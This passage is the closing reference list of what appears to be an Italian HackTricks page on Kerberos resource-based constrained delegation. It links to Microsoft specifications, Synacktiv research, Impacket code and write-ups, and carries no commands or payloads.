- [7] [Promemoria rapido per Linux con sintassi aggiornata](https://tldrbins.github.io/rbcd/)
- [8] [0xdf – HTB Bruno (firma LDAP disattivata → relay Kerberos a RBCD)](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [9] [Synacktiv - Esplorazione di RBCD tra domini e foreste](https://www.synacktiv.com/en/publications/exploring-cross-domain-cross-forest-rbcd.html)
- [10] [Synacktiv - Esplorazione di RBCD tra domini e foreste: parte 2](https://www.synacktiv.com/en/publications/exploring-cross-domain-cross-forest-rbcd-part-2.html)
- [11] [Ramo Impacket di Synacktiv - cross_forest_rbcd](https://github.com/synacktiv/impacket/tree/cross_forest_rbcd)
- [12] [Microsoft Learn - Panoramica della delega vincolata Kerberos](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [13] [Specifiche aperte Microsoft - S4U2Self tra domini](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/f35b6902-6f5e-4cd0-be64-c50bbaaf54a5)
- [14] [Specifiche aperte Microsoft - SamrChangePasswordUser](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-samr/9699d8ca-e1a4-433c-a8c3-d7bebeb01476)
- [15] [Microsoft Learn - Rilevare e correggere l'uso di RC4 in Kerberos](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)
- [16] [Specifiche aperte Microsoft – Dettagli di S4U2Proxy](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/bde93b0e-f3c9-4ddf-9cd5-e9c237331c90)
- [17] [James Forshaw - Sfruttare RBCD usando un normale account utente](https://www.tiraniddo.dev/2022/05/exploiting-rbcd-using-normal-user.html)
- [18] [Hunter Wade - Abuso della delega vincolata senza transizione di protocollo con account senza SPN](https://hunio.org/security/abusing-constrained-delegation-without-protocol-transition-against-spn-less-accounts/)
- [19] [Sprocket Security - Abuso della delega vincolata senza transizione di protocollo con account senza SPN](https://www.sprocketsecurity.com/blog/abusing-constrained-delegation-without-protocol-transition-against-spn-less-accounts)
- [20] [PR #2324 di Impacket - S4U2Proxy con U2U](https://github.com/fortra/impacket/pull/2324)
- [21] [Microsoft MS-SFU - Uso di ServicesAllowedToSendForwardedTicketsTo](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/6d76bf10-3c48-4e14-9992-df1bd456455e)
- [22] [Microsoft Learn - Abilitare la registrazione degli eventi Kerberos](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/enable-kerberos-event-logging)


{{#include ../../banners/hacktricks-training.md}}
